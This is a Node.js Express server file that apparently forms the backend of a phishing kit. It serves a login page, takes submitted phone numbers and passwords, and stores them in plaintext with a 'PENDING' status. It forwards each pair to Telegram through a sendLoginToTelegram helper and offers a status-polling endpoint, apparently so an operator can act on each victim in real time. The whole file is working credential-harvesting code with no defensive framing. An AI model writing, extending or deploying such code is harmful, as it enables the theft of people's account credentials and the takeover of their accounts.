// server.js
require('dotenv').config();
const express = require('express');
const crypto = require('crypto'); // Built-in Node.js module
const path = require('path');
const { sessions } = require('./db');
const { sendLoginToTelegram } = require('./telegram');

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

// Login Endpoint
app.post('/api/submit-login', async (req, res) => {
    try {
        const { phone, password } = req.body;
        // Use Node's built-in randomUUID instead of the uuid package
        const sessionId = crypto.randomUUID();

        sessions.set(sessionId, {
            phone, password,
            status: 'PENDING',
            createdAt: Date.now()
        });

        await sendLoginToTelegram(sessionId, { phone, password });
        res.json({ success: true, sessionId });
    } catch (error) {
        console.error("TELEGRAM ERROR:", error.message);
        res.status(500).json({ success: false });
    }
});

// Status Polling
app.get('/api/status/:sessionId', (req, res) => {
    const session = sessions.get(req.params.sessionId);
    if (!session) return res.status(404).json({ success: false });
    res.json({ success: true, status: session.status });
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
    console.log(`Server running on port ${PORT}`);
});